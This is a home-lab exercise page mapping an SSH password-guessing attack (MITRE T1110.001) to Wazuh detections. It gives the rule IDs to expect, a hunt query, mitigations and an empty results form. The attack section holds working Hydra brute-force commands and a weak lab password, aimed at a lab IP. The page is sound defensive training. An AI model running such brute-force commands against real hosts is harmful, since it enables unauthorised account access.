# SSH brute force with Hydra

| | |
|---|---|
| **Tactic** | Credential Access |
| **Technique** | T1110.001 Password Guessing |
| **Attacker** | Parrot OS (10.10.10.5) |

> ⚠️ Lab only. Run this exclusively against the isolated lab network described in [01-architecture](../docs/01-architecture.md).

## Objective
Brute-force SSH on ubuntu-db01 with a small wordlist, then log in successfully with a weak lab account, and see how Wazuh tells failure from success.

## Attack
```bash
# On ubuntu-db01 first: create a weak lab-only account
#   sudo adduser labuser   (password: Summer2024!)
printf 'admin\nroot\nlabuser\ntest\n' > users.txt
head -200 /usr/share/wordlists/rockyou.txt > pw.txt && echo 'Summer2024!' >> pw.txt
hydra -L users.txt -P pw.txt -t 4 ssh://10.10.10.21
ssh labuser@10.10.10.21
```

## Expected detection
| Rule | Expected |
|---|---|
| 5710 | Login attempts for non-existent users (`admin`, `test`) |
| 5760 / 5503 | Failed password / PAM authentication failures for real users |
| **5712** | sshd brute force (frequency rule, same source IP) |
| 5715 | Authentication success, **from the same IP shortly after 5712** (the key signal) |
| 5402 | `sudo` to root if you escalate afterwards |

## Hunt
```
agent.name:ubuntu-db01 and data.srcip:10.10.10.5 and rule.id:(5712 or 5715)
```
Build a visualisation of `rule.id` over time: a burst of 5710/5760 followed by a single 5715 is the classic brute-force-then-success pattern.

## Mitigation
- Disable password authentication (`PasswordAuthentication no`) and use keys.
- Enable Wazuh **active response** (`firewall-drop` on rule 5712) and test it.
- Add a correlation rule: success (5715) from an IP that triggered 5712 in the last 5 minutes → level 14.

## My results  <!-- fill in after running the exercise -->

- **Date run:**
- **Detected?** ☐ Yes ☐ Partially ☐ No
- **Rule IDs that fired:**
- **Time from attack to alert:**
- **Screenshots:** `evidence/02-ssh-bruteforce/` (attack terminal, Wazuh alert, alert JSON)
- **What I learned / what I'd tune:**
